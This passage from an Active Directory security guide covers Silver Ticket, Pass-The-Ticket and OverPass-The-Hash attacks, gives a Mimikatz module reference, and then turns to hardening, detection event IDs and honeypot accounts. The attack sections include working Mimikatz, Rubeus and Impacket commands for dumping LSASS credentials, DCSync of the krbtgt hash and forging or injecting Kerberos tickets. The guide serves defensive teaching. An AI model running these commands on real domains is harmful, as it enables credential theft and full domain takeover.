  │ Ticket Type          │ Forged TGT           │ Forged Service Ticket│
  ├──────────────────────┼──────────────────────┼──────────────────────┤
  │ Encrypted With       │ krbtgt hash          │ Service account hash │
  ├──────────────────────┼──────────────────────┼──────────────────────┤
  │ Scope                │ ENTIRE domain        │ ONE specific service │
  ├──────────────────────┼──────────────────────┼──────────────────────┤
  │ Contacts KDC         │ Yes (for TGS-REQ)    │ No (goes directly   │
  │                      │                      │ to service)          │
  ├──────────────────────┼──────────────────────┼──────────────────────┤
  │ Detectability        │ Moderate (TGS logs)  │ LOW (no KDC logs)   │
  ├──────────────────────┼──────────────────────┼──────────────────────┤
  │ Prerequisite         │ krbtgt hash          │ Service account hash │
  │                      │ (requires DA/DCSync) │ (Kerberoast, LSASS) │
  ├──────────────────────┼──────────────────────┼──────────────────────┤
  │ Persistence Duration │ Until krbtgt reset   │ Until service acct   │
  │                      │ TWICE                │ password change       │
  ├──────────────────────┼──────────────────────┼──────────────────────┤
  │ PAC Validation       │ KDC validates PAC    │ Service often DOES   │
  │                      │                      │ NOT validate PAC     │
  ├──────────────────────┼──────────────────────┼──────────────────────┤
  │ Impact               │ Total domain control │ Access to one service│
  └──────────────────────┴──────────────────────┴──────────────────────┘

SILVER TICKET CREATION WITH MIMIKATZ:

  mimikatz # kerberos::golden /user:Administrator
            /domain:corp.com
            /sid:S-1-5-21-1234567890-1234567890-1234567890
            /target:sqlserver.corp.com
            /service:MSSQLSvc
            /rc4:e19ccf75ee54e06b06a5907af13cef42
            /ptt

  Parameters:
    /target   — Target server FQDN
    /service  — Service type (CIFS, HTTP, MSSQLSvc, HOST, etc.)
    /rc4      — Service account NTLM hash (not krbtgt)

  COMMON SILVER TICKET TARGETS:
    ┌────────────────┬──────────────────────────────────────────┐
    │ Service        │ What You Get                              │
    ├────────────────┼──────────────────────────────────────────┤
    │ CIFS           │ File share access on target server       │
    │ HOST           │ PsExec, scheduled tasks, WMI on target  │
    │ HTTP           │ Web application access                   │
    │ MSSQLSvc       │ SQL Server access                        │
    │ LDAP           │ AD queries on Domain Controller          │
    │ exchange       │ Exchange mailbox access                   │
    └────────────────┴──────────────────────────────────────────┘
```

```mermaid
graph LR
    subgraph GT["🥇 GOLDEN TICKET"]
        GT1["Forge TGT"] --> GT2["Contact KDC<br/>for service ticket"]
        GT2 --> GT3["Access ANY service<br/>in entire domain"]
    end
    subgraph ST["🥈 SILVER TICKET"]
        ST1["Forge Service Ticket"] --> ST2["Go directly to<br/>target service"]
        ST2 --> ST3["Access ONE specific<br/>service only"]
    end
    
    K["🔑 krbtgt hash"] --> GT1
    S["🔑 Service account hash"] --> ST1

    style GT fill:#e94560,stroke:#1a1a2e,color:#fff
    style ST fill:#0f3460,stroke:#1a1a2e,color:#fff
    style K fill:#533483,stroke:#fff,color:#fff
    style S fill:#533483,stroke:#fff,color:#fff
```

## 16.3 Silver Ticket Defense

```
DEFENDING AGAINST SILVER TICKETS:

  ┌───┬──────────────────────────────────────────────────────────────┐
  │ # │ Defense Measure                                              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 1 │ ENABLE PAC VALIDATION:                                     │
  │   │ Configure services to validate PAC with the KDC.           │
  │   │ This catches forged tickets with invalid PAC signatures.   │
  │   │ Registry: ValidateKdcPacSignature = 1                      │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 2 │ USE gMSAs FOR SERVICE ACCOUNTS:                            │
  │   │ 120-char auto-rotating passwords = uncrackable.            │
  │   │ If you can't get the hash, you can't forge the ticket.    │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 3 │ MONITOR SERVICE ACCESS WITHOUT TGS-REQ:                   │
  │   │ If a service access log exists but no corresponding        │
  │   │ Event ID 4769 on the DC, it may be a Silver Ticket.       │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 4 │ ROTATE SERVICE ACCOUNT PASSWORDS:                          │
  │   │ Regular rotation limits the window for Silver Tickets.     │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 5 │ AES ENCRYPTION:                                            │
  │   │ Makes forging more difficult (but not impossible).         │
  └───┴──────────────────────────────────────────────────────────────┘
```

---

# 17. PTT — Pass-The-Ticket Attack

## 17.1 What Is Pass-The-Ticket

```
PASS-THE-TICKET (PTT):

  Pass-The-Ticket is an attack where an attacker STEALS an existing
  Kerberos ticket (TGT or service ticket) from memory and INJECTS
  it into their own session to impersonate the ticket's owner.

  KEY DIFFERENCE FROM OTHER ATTACKS:
    - PTH: Uses a stolen HASH to authenticate via NTLM
    - PTT: Uses a stolen TICKET to authenticate via Kerberos
    - Golden Ticket: FORGES a new TGT
    - Silver Ticket: FORGES a new service ticket
    - PTT: STEALS an existing, legitimate ticket

  REAL-WORLD ANALOGY:
    PTH = Copying someone's fingerprint
    PTT = Stealing someone's actual wristband at a resort
    Golden Ticket = Forging a new wristband with the master mold

  WHAT THE ATTACKER NEEDS:
    ✓ Access to a machine where the target user is logged in
    ✓ Admin rights on that machine (to access LSASS memory)
    ✓ The ticket from LSASS memory
    ✗ Does NOT need the user's password
    ✗ Does NOT need the user's hash
```

## 17.2 PTT Attack Flow

```
PASS-THE-TICKET — ATTACK WALKTHROUGH:

  STEP 1 — COMPROMISE A MACHINE:
    Attacker gains admin access to a workstation or server
    where a target user is currently logged in.

  STEP 2 — EXPORT TICKETS FROM MEMORY:
    Mimikatz:
      sekurlsa::tickets /export
    This exports ALL Kerberos tickets from LSASS memory as .kirbi files.

    Rubeus:
      Rubeus.exe dump
      Rubeus.exe dump /user:targetadmin
    Exports tickets in base64 format.

  STEP 3 — INJECT THE STOLEN TICKET:
    Mimikatz:
      kerberos::ptt ticket.kirbi
    Injects the stolen ticket into the attacker's current session.

    Rubeus:
      Rubeus.exe ptt /ticket:base64_ticket_data

  STEP 4 — ACCESS RESOURCES AS THE VICTIM:
    The attacker now has the victim's Kerberos tickets.
    They can access any resource the victim has tickets for.

  PTT vs PTH COMPARISON:
    ┌──────────────────┬───────────────────────┬───────────────────────┐
    │ Feature          │ Pass-The-Hash (PTH)   │ Pass-The-Ticket (PTT) │
    ├──────────────────┼───────────────────────┼───────────────────────┤
    │ Protocol         │ NTLM                  │ Kerberos              │
    │ Stolen Material  │ NTLM hash             │ Kerberos ticket       │
    │ Expiration       │ Hash never expires    │ Ticket expires        │
    │                  │ (until password change)│ (10 hours default)   │
    │ Scope            │ Any NTLM-capable svc  │ Specific service     │
    │ Detection        │ NTLM logon events     │ Kerberos logon events│
    │ Persistence      │ Long-term             │ Short-term           │
    └──────────────────┴───────────────────────┴───────────────────────┘
```

## 17.3 PTT Defense

```
DEFENDING AGAINST PASS-THE-TICKET:

  ┌───┬──────────────────────────────────────────────────────────────┐
  │ # │ Defense Measure                                              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 1 │ CREDENTIAL GUARD: Protects LSASS memory. Tickets stored   │
  │   │ in isolated VBS process instead of accessible memory.       │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 2 │ REDUCE TICKET LIFETIME: Shorter TGT lifetime (4 hours)    │
  │   │ means stolen tickets expire faster.                         │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 3 │ PROTECTED USERS GROUP: Prevents credential delegation,    │
  │   │ reduces ticket lifetime, forces Kerberos AES.              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 4 │ MONITOR ANOMALOUS LOGONS: Event ID 4624 with Kerberos     │
  │   │ from unexpected source IPs and machine names.              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 5 │ LSA PROTECTION: RunAsPPL prevents unsigned code from      │
  │   │ accessing LSASS memory where tickets are stored.           │
  └───┴──────────────────────────────────────────────────────────────┘
```

---

# 18. OPTH — OverPass-The-Hash (Pass-The-Key)

## 18.1 What Is OverPass-The-Hash

```
OVERPASS-THE-HASH (OPTH) / PASS-THE-KEY:

  OverPass-The-Hash is an attack where the attacker uses a stolen
  NTLM hash to request a KERBEROS TGT, then uses that TGT for
  authentication instead of using the hash directly via NTLM.

  THE CLEVER TRICK:
    Normal PTH: Uses hash → NTLM authentication (detectable)
    OPTH:       Uses hash → Requests Kerberos TGT → Kerberos auth
    
    The attacker CONVERTS an NTLM hash into a Kerberos ticket.
    This works because RC4-HMAC Kerberos encryption (etype 23)
    uses the NTLM hash directly as the encryption key.

  WHY OPTH IS STEALTHIER THAN PTH:
    - PTH generates NTLM authentication logs (detectable)
    - OPTH generates Kerberos authentication logs (looks normal)
    - NTLM auth is increasingly monitored and restricted
    - Kerberos auth is expected and trusted
    - OPTH blends in with legitimate Kerberos traffic

  REAL-WORLD ANALOGY:
    PTH = Using a stolen house key to enter through the BACK DOOR
           (the back door has a camera — you get caught)
    OPTH = Using the stolen house key to get a VISITOR BADGE from
           the front desk, then entering through the FRONT DOOR
           (the front door has no camera — you blend in)
```

## 18.2 OPTH Attack Flow

```
OVERPASS-THE-HASH — ATTACK WALKTHROUGH:

  STEP 1 — OBTAIN THE NTLM HASH:
    Same as PTH — extract from LSASS, SAM, NTDS.dit.
    Mimikatz: sekurlsa::logonpasswords
    Hash: e19ccf75ee54e06b06a5907af13cef42

  STEP 2 — REQUEST A KERBEROS TGT USING THE HASH:
    Mimikatz:
      sekurlsa::pth /user:Administrator
                    /domain:corp.com
                    /ntlm:e19ccf75ee54e06b06a5907af13cef42
                    /run:powershell.exe

    Rubeus:
      Rubeus.exe asktgt /user:Administrator
                        /rc4:e19ccf75ee54e06b06a5907af13cef42
                        /ptt

    Impacket:
      getTGT.py corp.com/Administrator -hashes :e19ccf75ee54...
      export KRB5CCNAME=Administrator.ccache

    What happens behind the scenes:
    1. The tool sends an AS-REQ to the KDC
    2. The encrypted timestamp uses the NTLM hash as the key
       (because RC4-HMAC uses NTLM hash directly)
    3. The KDC validates and returns a TGT
    4. The attacker now has a LEGITIMATE TGT

  STEP 3 — USE THE TGT FOR KERBEROS AUTHENTICATION:
    Now the attacker uses Kerberos (not NTLM) for everything.
    All authentication appears as normal Kerberos traffic.

  OPTH vs PTH vs PTT — COMPLETE COMPARISON:
    ┌──────────────────┬──────────────────┬──────────────────┬──────────────────┐
    │ Feature          │ PTH              │ OPTH             │ PTT              │
    ├──────────────────┼──────────────────┼──────────────────┼──────────────────┤
    │ Stolen Material  │ NTLM Hash        │ NTLM Hash        │ Kerberos Ticket  │
    │ Auth Protocol    │ NTLM             │ Kerberos         │ Kerberos         │
    │ Contacts KDC     │ No (DC verifies  │ Yes (gets TGT)   │ No (uses stolen │
    │                  │ NTLM directly)   │                  │ ticket directly) │
    │ Stealth          │ Low (NTLM logs)  │ HIGH (Kerberos)  │ Medium           │
    │ Persistence      │ Until pwd change │ Until TGT expiry │ Until TGT expiry │
    │ Scope            │ NTLM services    │ All Kerberos svcs│ Specific ticket  │
    └──────────────────┴──────────────────┴──────────────────┴──────────────────┘
```

```mermaid
sequenceDiagram
    participant A as ⚔️ Attacker
    participant V as 💻 Victim
    participant KDC as 🏛️ KDC
    participant S as 🖥️ Target Service

    Note over A,V: Step 1: Steal NTLM hash
    A->>V: Extract hash from LSASS
    V->>A: NTLM Hash: e19ccf75...

    Note over A,KDC: Step 2: Convert hash to Kerberos TGT
    A->>KDC: AS-REQ with timestamp<br/>encrypted using NTLM hash<br/>(RC4-HMAC etype 23)
    Note over KDC: Validates pre-auth<br/>Hash matches<br/>Issues TGT
    KDC->>A: AS-REP with valid TGT

    Note over A,S: Step 3: Use Kerberos (not NTLM)
    A->>KDC: TGS-REQ with TGT
    KDC->>A: TGS-REP with service ticket
    A->>S: AP-REQ (Kerberos auth)
    S->>A: ACCESS GRANTED
    Note over A,S: Looks like normal Kerberos traffic!
```

## 18.3 OPTH Defense

```
DEFENDING AGAINST OVERPASS-THE-HASH:

  ┌───┬──────────────────────────────────────────────────────────────┐
  │ # │ Defense Measure                                              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 1 │ ENFORCE AES ENCRYPTION:                                    │
  │   │ Disable RC4-HMAC (etype 23) wherever possible.             │
  │   │ OPTH relies on RC4 using NTLM hash as key.                │
  │   │ AES uses a different key derived from the password.        │
  │   │ GPO: Network Security: Configure encryption types allowed  │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 2 │ CREDENTIAL GUARD: Prevents NTLM hash extraction.          │
  │   │ No hash = No OPTH.                                         │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 3 │ DETECT RC4 KERBEROS REQUESTS:                              │
  │   │ Event ID 4768 with Encryption Type 0x17 (RC4-HMAC).       │
  │   │ If AES is standard, any RC4 request is suspicious.        │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 4 │ PROTECTED USERS GROUP:                                     │
  │   │ Members MUST use AES. RC4 is blocked.                      │
  │   │ Prevents OPTH for protected accounts.                      │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 5 │ LSA PROTECTION + CREDENTIAL GUARD:                         │
  │   │ Prevent hash extraction from LSASS memory.                 │
  └───┴──────────────────────────────────────────────────────────────┘
```

---

# PART VII — TOOLS & WEAPONIZATION

---

# 19. Mimikatz — The Swiss Army Knife of AD Attacks

## 19.1 What Is Mimikatz

```
MIMIKATZ — THE MOST DANGEROUS TOOL IN AD SECURITY:

  Mimikatz is an open-source tool created by Benjamin Delpy
  (gentilkiwi) in 2011. Originally written to demonstrate
  weaknesses in Windows authentication, it has become THE
  standard tool for Active Directory attacks.

  REAL-WORLD ANALOGY:
    Mimikatz is like a MASTER LOCKPICK SET that can:
    - Read the combination from any lock's internals (dump hashes)
    - Create perfect copies of any key (forge tickets)
    - Open doors with copied keys (pass-the-hash/ticket)
    - Read the diary of the building's security guard (LSASS memory)

  WHAT MIMIKATZ CAN DO:
    ✓ Extract plaintext passwords from memory (LSASS)
    ✓ Extract NTLM hashes from memory and databases
    ✓ Extract Kerberos tickets from memory
    ✓ Forge Golden Tickets (TGTs)
    ✓ Forge Silver Tickets (service tickets)
    ✓ Perform Pass-The-Hash attacks
    ✓ Perform Pass-The-Ticket attacks
    ✓ Perform OverPass-The-Hash attacks
    ✓ Perform DCSync attacks (remote NTDS.dit extraction)
    ✓ Dump SAM database credentials
    ✓ Dump LSA secrets
    ✓ Extract cached domain credentials

  HOW MIMIKATZ WORKS — LSASS PROCESS:
    Windows stores credentials in the LSASS (Local Security
    Authority Subsystem Service) process for SSO functionality.
    LSASS keeps in memory:
    - NTLM hashes (for NTLM authentication)
    - Kerberos tickets (TGTs and service tickets)
    - Plaintext passwords (in some configurations)
    - WDigest passwords (older Windows — plaintext!)

    Mimikatz reads LSASS process memory using debug privileges
    (SeDebugPrivilege) and extracts all stored credentials.

  REQUIRES: Local Administrator or SYSTEM privileges on target.
```

## 19.2 Key Mimikatz Modules and Commands

```
MIMIKATZ MODULES — COMPLETE REFERENCE:

  ╔══════════════════════════════════════════════════════════════════╗
  ║  MODULE: sekurlsa — CREDENTIAL EXTRACTION FROM LSASS          ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║                                                                 ║
  ║  sekurlsa::logonpasswords                                       ║
  ║    Dumps ALL credentials from LSASS memory.                    ║
  ║    Returns: Usernames, domains, NTLM hashes, and sometimes    ║
  ║    plaintext passwords (WDigest).                               ║
  ║    USE CASE: First command after gaining admin access.          ║
  ║                                                                 ║
  ║  sekurlsa::tickets /export                                      ║
  ║    Exports all Kerberos tickets from LSASS to .kirbi files.    ║
  ║    USE CASE: Steal TGTs for Pass-The-Ticket.                   ║
  ║                                                                 ║
  ║  sekurlsa::pth /user:Admin /ntlm:HASH /domain:DOMAIN          ║
  ║    Performs Pass-The-Hash or OverPass-The-Hash.                 ║
  ║    Creates new process with injected NTLM hash.                ║
  ║    USE CASE: Lateral movement with stolen hash.                ║
  ║                                                                 ║
  ║  sekurlsa::ekeys                                                ║
  ║    Dumps Kerberos encryption keys from memory.                 ║
  ║    Returns AES128, AES256, and RC4 keys.                       ║
  ║    USE CASE: OverPass-The-Hash with AES keys.                  ║
  ╚══════════════════════════════════════════════════════════════════╝

  ╔══════════════════════════════════════════════════════════════════╗
  ║  MODULE: kerberos — KERBEROS TICKET MANIPULATION               ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║                                                                 ║
  ║  kerberos::golden                                               ║
  ║    Forges a Golden Ticket (TGT) using krbtgt hash.             ║
  ║    Also used for Silver Tickets (with /service and /target).   ║
  ║    USE CASE: Domain persistence, privilege escalation.         ║
  ║                                                                 ║
  ║  kerberos::ptt /ticket:FILE.kirbi                               ║
  ║    Pass-The-Ticket — injects a .kirbi ticket into session.     ║
  ║    USE CASE: Use stolen or forged tickets.                     ║
  ║                                                                 ║
  ║  kerberos::list                                                 ║
  ║    Lists all Kerberos tickets in current session.              ║
  ║                                                                 ║
  ║  kerberos::purge                                                ║
  ║    Purges all Kerberos tickets from current session.            ║
  ║    USE CASE: Clean up before injecting new tickets.            ║
  ╚══════════════════════════════════════════════════════════════════╝

  ╔══════════════════════════════════════════════════════════════════╗
  ║  MODULE: lsadump — DOMAIN & LOCAL CREDENTIAL DUMPING           ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║                                                                 ║
  ║  lsadump::dcsync /domain:DOMAIN /user:USER                     ║
  ║    DCSync — Requests replication data from DC.                 ║
  ║    Extracts ANY user's hash remotely without touching DC.      ║
  ║    USE CASE: Get krbtgt hash for Golden Ticket.                ║
  ║    Example: lsadump::dcsync /user:krbtgt                       ║
  ║    Example: lsadump::dcsync /all /csv                          ║
  ║                                                                 ║
  ║  lsadump::sam                                                   ║
  ║    Dumps the SAM database (local accounts).                    ║
  ║    USE CASE: Get local admin hash for PTH to other machines.   ║
  ║                                                                 ║
  ║  lsadump::lsa /patch                                            ║
  ║    Dumps LSA secrets from the DC.                              ║
  ║    Returns all domain user NTLM hashes (on DC only).           ║
  ║    USE CASE: Alternative to DCSync when already on DC.         ║
  ║                                                                 ║
  ║  lsadump::secrets                                               ║
  ║    Dumps LSA secrets (service account passwords, etc.).        ║
  ║    USE CASE: Extract stored service credentials.               ║
  ╚══════════════════════════════════════════════════════════════════╝

  PRIVILEGE ESCALATION (first command in Mimikatz):
    privilege::debug
    Enables SeDebugPrivilege — required to access LSASS memory.
    token::elevate
    Elevates to SYSTEM token — maximum local privileges.
```

```mermaid
graph TD
    M["🔧 MIMIKATZ"] --> S["sekurlsa Module"]
    M --> K["kerberos Module"]
    M --> L["lsadump Module"]

    S --> S1["logonpasswords<br/>Dump all creds from LSASS"]
    S --> S2["tickets /export<br/>Export Kerberos tickets"]
    S --> S3["pth<br/>Pass-The-Hash / OPTH"]
    S --> S4["ekeys<br/>Dump Kerberos keys"]

    K --> K1["golden<br/>Forge Golden/Silver Ticket"]
    K --> K2["ptt<br/>Pass-The-Ticket"]
    K --> K3["list / purge<br/>Manage tickets"]

    L --> L1["dcsync<br/>Remote hash extraction"]
    L --> L2["sam<br/>Local account hashes"]
    L --> L3["lsa /patch<br/>Domain hashes on DC"]
    L --> L4["secrets<br/>Service credentials"]

    S1 -.-> PTH["Pass-The-Hash"]
    S2 -.-> PTT["Pass-The-Ticket"]
    S3 -.-> OPTH["OverPass-The-Hash"]
    K1 -.-> GT["Golden Ticket"]
    K1 -.-> ST["Silver Ticket"]
    L1 -.-> GT

    style M fill:#e94560,stroke:#1a1a2e,color:#fff
    style S fill:#0f3460,stroke:#fff,color:#fff
    style K fill:#0f3460,stroke:#fff,color:#fff
    style L fill:#0f3460,stroke:#fff,color:#fff
```

## 19.3 Detecting and Defending Against Mimikatz

```
DEFENDING AGAINST MIMIKATZ:

  ┌───┬──────────────────────────────────────────────────────────────┐
  │ # │ Defense Measure                                              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 1 │ CREDENTIAL GUARD (Windows 10/Server 2016+):                │
  │   │ Moves credential storage to isolated VBS process.          │
  │   │ Mimikatz CANNOT access credentials in VBS.                 │
  │   │ THE single most effective defense against Mimikatz.        │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 2 │ LSA PROTECTION (RunAsPPL):                                 │
  │   │ Runs LSASS as Protected Process Light.                     │
  │   │ Only Microsoft-signed code can access LSASS.               │
  │   │ Enable: Reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa │
  │   │         /v RunAsPPL /t REG_DWORD /d 1                     │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 3 │ DISABLE WDigest AUTHENTICATION:                            │
  │   │ WDigest stores PLAINTEXT passwords in LSASS.               │
  │   │ Disabled by default in Windows 8.1 / Server 2012 R2+.     │
  │   │ Verify: Reg query HKLM\SYSTEM\...\WDigest                 │
  │   │         UseLogonCredential should be 0.                     │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 4 │ ANTIVIRUS / EDR:                                           │
  │   │ Modern EDR detects Mimikatz signatures and behavior.       │
  │   │ But attackers use custom builds, in-memory execution,      │
  │   │ and reflective DLL injection to bypass detection.          │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 5 │ RESTRICT DEBUG PRIVILEGES:                                 │
  │   │ SeDebugPrivilege is required for Mimikatz.                 │
  │   │ GPO: Remove "Debug programs" from local admin group.       │
  │   │ Only grant to specific accounts that need it.              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 6 │ MONITOR FOR MIMIKATZ BEHAVIOR:                             │
  │   │ Sysmon Event ID 10: Process access to LSASS.              │
  │   │ Event ID 4688: Process creation (mimikatz.exe).            │
  │   │ Event ID 4672: Special privilege assignment (Debug).       │
  │   │ Monitor for known Mimikatz command strings in logs.        │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 7 │ PROTECTED USERS GROUP:                                     │
  │   │ Members: No NTLM auth, no WDigest, no delegation,         │
  │   │ no credential caching. Limits what Mimikatz can extract.   │
  └───┴──────────────────────────────────────────────────────────────┘

  MIMIKATZ DETECTION EVENT IDS:
    ┌────────────┬────────────────────────────────────────────────────┐
    │ Event ID   │ Indicates                                          │
    ├────────────┼────────────────────────────────────────────────────┤
    │ 4672       │ Special privileges assigned (SeDebugPrivilege)    │
    │ 4688       │ New process created (look for mimikatz.exe)       │
    │ 4624 (T9)  │ Logon Type 9 — PTH/OPTH activity                │
    │ 4648       │ Explicit credentials used (PTH indicator)        │
    │ 4662       │ Directory object access (DCSync indicator)       │
    │ 4769       │ Kerberos TGS request (Kerberoasting indicator)   │
    │ 4768       │ Kerberos TGT request (OPTH/AS-REP Roasting)     │
    │ Sysmon 10  │ Process access to LSASS (credential dump)        │
    │ Sysmon 1   │ Process creation with Mimikatz indicators        │
    └────────────┴────────────────────────────────────────────────────┘
```

---

# PART VIII — DEFENSE, DETECTION & MASTERY

---

# 20. Active Directory Hardening — Comprehensive Defense Guide

## 20.1 Tiered Administration Model

```
TIERED ADMINISTRATION — THE FOUNDATION OF AD SECURITY:

  The tiered admin model prevents credential theft from cascading
  across the environment. Admin accounts from one tier NEVER log
  into systems in another tier.

  ┌─────────────────────────────────────────────────────────────────┐
  │                    TIER 0 — DOMAIN LEVEL                       │
  │  Assets: Domain Controllers, AD, PKI, SIEM                    │
  │  Accounts: Domain Admins, Enterprise Admins                   │
  │  Access: ONLY from Tier 0 PAWs                                │
  │  Rule: Tier 0 admins NEVER log into Tier 1 or Tier 2 systems │
  ├─────────────────────────────────────────────────────────────────┤
  │                    TIER 1 — SERVER LEVEL                       │
  │  Assets: Application servers, databases, file servers         │
  │  Accounts: Server administrators                               │
  │  Access: ONLY from Tier 1 PAWs                                │
  │  Rule: Tier 1 admins NEVER log into Tier 0 or Tier 2 systems │
  ├─────────────────────────────────────────────────────────────────┤
  │                    TIER 2 — WORKSTATION LEVEL                  │
  │  Assets: User workstations, laptops                           │
  │  Accounts: Help desk, desktop support                          │
  │  Access: Standard management tools                             │
  │  Rule: Tier 2 admins NEVER log into Tier 0 or Tier 1 systems │
  └─────────────────────────────────────────────────────────────────┘

  WHY: If a Domain Admin logs into a workstation (Tier 2),
  their hash is cached in LSASS on that workstation because
  of Kerberos SSO. If the workstation is compromised, the
  attacker extracts the DA hash and owns the entire domain.

  Tiered admin PREVENTS this by ensuring DA credentials are
  NEVER present on workstations or member servers.
```

## 20.2 AD Security Checklist

```
ACTIVE DIRECTORY SECURITY HARDENING CHECKLIST:

  CREDENTIAL PROTECTION:
  [x] Deploy Credential Guard on all Windows 10+ / Server 2016+
  [x] Enable LSA Protection (RunAsPPL) on all systems
  [x] Disable WDigest authentication (UseLogonCredential = 0)
  [x] Add privileged accounts to Protected Users group
  [x] Deploy LAPS for local admin password management
  [x] Implement tiered administration model
  [x] Use Privileged Access Workstations (PAWs) for Tier 0

  KERBEROS HARDENING:
  [x] Enforce AES encryption (disable RC4 where possible)
  [x] Enable Kerberos pre-authentication on ALL accounts
  [x] Use gMSAs for service accounts (eliminates Kerberoasting)
  [x] Reduce TGT lifetime (4-6 hours instead of 10)
  [x] Reset krbtgt password every 180 days
  [x] Enable PAC validation on services

  NTLM RESTRICTION:
  [x] Restrict NTLM via GPO (audit first, then deny)
  [x] Enable SMB Signing (prevents NTLM relay)
  [x] Enable EPA (Extended Protection for Authentication)

  ACCESS CONTROL:
  [x] Audit and minimize Domain Admin membership
  [x] Remove unnecessary Replicating Directory Changes rights
  [x] Restrict who can modify servicePrincipalName attributes
  [x] Audit trust relationships regularly
  [x] Implement least privilege for all accounts

  MONITORING:
  [x] Forward all DC logs to central SIEM
  [x] Alert on critical Event IDs (4662, 4768, 4769, 4672)
  [x] Deploy honeypot accounts (trigger on authentication)
  [x] Use BloodHound for attack path analysis
  [x] Monitor for DCSync from non-DC machines
  [x] Monitor for RC4 Kerberos requests in AES environment
```

---

# 21. Detection & Monitoring — Catching AD Attacks

## 21.1 Critical Windows Event IDs

```
CRITICAL EVENT IDS FOR AD ATTACK DETECTION:

  ┌──────────────┬────────────────────────────────────────────────────┐
  │ Event ID     │ What It Detects                                    │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4624         │ Successful logon. Check Logon Type:               │
  │              │   Type 3: Network logon (normal)                  │
  │              │   Type 9: NewCredentials (PTH indicator)           │
  │              │   Type 10: RemoteInteractive (RDP)                │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4625         │ Failed logon. Brute force / password spray.       │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4648         │ Explicit credentials used. PTH / OPTH indicator.  │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4662         │ Directory object access. DCSync detection.        │
  │              │ Alert: Non-DC machine triggering replication.     │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4672         │ Special privileges assigned (SeDebugPrivilege).   │
  │              │ Mimikatz needs this privilege.                    │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4720         │ User account created. Persistence mechanism.     │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4728/4732    │ Member added to security group.                  │
  │              │ Alert: Addition to Domain Admins, Enterprise Admins│
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4768         │ Kerberos TGT requested (AS-REQ).                 │
  │              │ Check: Encryption type (RC4 = suspicious if AES  │
  │              │ is standard). Pre-auth type 0 = AS-REP Roasting. │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4769         │ Kerberos service ticket requested (TGS-REQ).     │
  │              │ Bulk requests = Kerberoasting.                   │
  │              │ RC4 tickets in AES environment = suspicious.     │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4771         │ Kerberos pre-auth failed. Password spray.        │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ 4776         │ NTLM authentication attempt (credential          │
  │              │ validation). High volume = password spray.       │
  ├──────────────┼────────────────────────────────────────────────────┤
  │ Sysmon 10    │ Process accessed LSASS. Mimikatz / credential    │
  │              │ dump activity.                                    │
  └──────────────┴────────────────────────────────────────────────────┘
```

## 21.2 Honeypot Accounts

```
HONEYPOT ACCOUNTS — DECEPTION TECHNOLOGY FOR AD:

  A honeypot account is a FAKE account designed to detect attackers.
  No legitimate user or service should ever use these accounts.
  ANY authentication attempt is a confirmed indicator of attack.

  TYPES OF HONEYPOT ACCOUNTS:
  ┌──────────────────────┬────────────────────────────────────────────┐
  │ Honeypot Type        │ What It Detects                            │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ Pre-auth disabled    │ AS-REP Roasting attempts                  │
  │ account              │ (alert on any Event ID 4768 for this user)│
  ├──────────────────────┼────────────────────────────────────────────┤
  │ Account with SPN     │ Kerberoasting attempts                    │
  │ (strong password)    │ (alert on any Event ID 4769 for this SPN) │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ Fake Domain Admin    │ Credential stuffing / brute force         │
  │ account              │ (alert on any auth attempt)               │
  ├──────────────────────┼────────────────────────────────────────────┤
  │ Decoy computer       │ Lateral movement / network scanning       │
  │ account              │ (alert on any connection attempt)         │
  └──────────────────────┴────────────────────────────────────────────┘

  BEST PRACTICES:
  - Make honeypots look REAL (realistic names, group memberships)
  - Use strong passwords (prevent actual compromise)
  - Monitor with high-priority SIEM alerts
  - Place honeypots in locations attackers will enumerate
```

---

# 22. AD Attack Kill Chain — End-to-End Attack Flow

## 22.1 Complete AD Compromise Scenario

```
AD ATTACK KILL CHAIN — FROM ZERO TO DOMAIN ADMIN:

  PHASE 1 — INITIAL ACCESS:
    Attacker gains foothold via phishing, VPN exploit, or
    web application vulnerability. Gets a low-privilege
    domain user account on one workstation.

  PHASE 2 — ENUMERATION:
    Attacker uses BloodHound, PowerView, or LDAP queries to
    enumerate the entire AD structure:
    - All users, groups, computers
    - Trust relationships
    - Service accounts with SPNs
    - Accounts without pre-auth
    - Admin group memberships
    - Attack paths to Domain Admin

  PHASE 3 — CREDENTIAL HARVESTING:
    Attacker extracts credentials from the initial machine:
    - Mimikatz: sekurlsa::logonpasswords (LSASS)
    - Mimikatz: lsadump::sam (local accounts)
    - Check for cached credentials
